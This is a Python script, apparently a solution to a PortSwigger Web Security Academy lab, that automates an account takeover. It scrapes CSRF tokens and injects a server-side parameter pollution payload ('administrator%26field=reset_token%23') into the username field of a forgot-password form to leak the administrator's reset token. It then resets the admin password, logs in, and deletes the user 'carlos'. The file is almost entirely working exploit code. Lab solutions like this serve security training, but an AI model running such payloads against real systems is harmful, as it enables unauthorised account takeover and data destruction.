import requests
from bs4 import BeautifulSoup
import re

# Set the target lab site URL
site = '0a39000604b1e620817a02bc006700e7.web-security-academy.net'
# Create a session to maintain cookies across requests
s = requests.Session()

# Build the forgot password page URL
forgot_url = f'https://{site}/forgot-password'
# Get the forgot password page to extract CSRF token
forgot_page = s.get(forgot_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(forgot_page.text, 'html.parser')
# Find the CSRF token input field
csrf_input = soup.find('input', {'name': 'csrf'})
# Extract CSRF token value or use empty string if not found
csrf_token = csrf_input['value'] if csrf_input else ''

# Send normal password reset request to create a reset token for administrator
s.post(forgot_url, data={'csrf': csrf_token, 'username': 'administrator'})

# Get the forgot password page again to extract fresh CSRF token
forgot_page = s.get(forgot_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(forgot_page.text, 'html.parser')
# Find the CSRF token input field
csrf_input = soup.find('input', {'name': 'csrf'})
# Extract CSRF token value or use empty string if not found
csrf_token = csrf_input['value'] if csrf_input else ''

# Most Sketchy Line
# Prepare payload with server-side parameter pollution to inject field=reset_token parameter
payload_data = {
   'csrf': csrf_token,
   'username': 'administrator%26field=reset_token%23'
}

# Send POST request with polluted parameters to trigger reset token disclosure
reset_resp = s.post(forgot_url, data=payload_data)
# Use regex to extract the reset token from JSON response
token_match = re.search(r'"result":"([^"]+)"', reset_resp.text)
# Extract the reset token from regex match
reset_token = token_match.group(1)

# Build the password reset URL with the extracted token
reset_url = f'https://{site}/forgot-password?reset_token={reset_token}'
# Get the password reset page to extract CSRF token for password change
reset_page = s.get(reset_url)
# Parse the password reset page HTML
soup = BeautifulSoup(reset_page.text, 'html.parser')
# Find the CSRF token input field on password reset form
csrf_input = soup.find('input', {'name': 'csrf'})
# Extract CSRF token value or use empty string if not found
csrf_token = csrf_input['value'] if csrf_input else ''

# Prepare password change data with all required fields including username
new_pass_data = {
   'csrf': csrf_token,
   'reset_token': reset_token,
   'username': 'administrator',
   'new-password-1': 'newpass123',
   'new-password-2': 'newpass123'
}
# Submit password change form to set new administrator password
pass_resp = s.post(reset_url, data=new_pass_data)
# Print the HTTP status code of password change operation
print("Password change response:", pass_resp.status_code)

# Build the login page URL
login_url = f'https://{site}/login'
# Get the login page to extract CSRF token
login_page = s.get(login_url)
# Parse the login page HTML
soup = BeautifulSoup(login_page.text, 'html.parser')
# Find the CSRF token input field on login form
csrf_input = soup.find('input', {'name': 'csrf'})
# Extract CSRF token value or use empty string if not found
csrf_token = csrf_input['value'] if csrf_input else ''

# Prepare login credentials with administrator username and new password
login_data = {
   'csrf': csrf_token,
   'username': 'administrator',
   'password': 'newpass123'
}
# Submit login form to authenticate as administrator
login_resp = s.post(login_url, data=login_data)

# Get the admin panel page to verify admin access
admin_resp = s.get(f'https://{site}/admin')
# Check if successfully accessed admin panel and delete carlos if so
if "Admin panel" in admin_resp.text:
   # Send GET request to delete carlos user
   s.get(f'https://{site}/admin/delete?username=carlos')

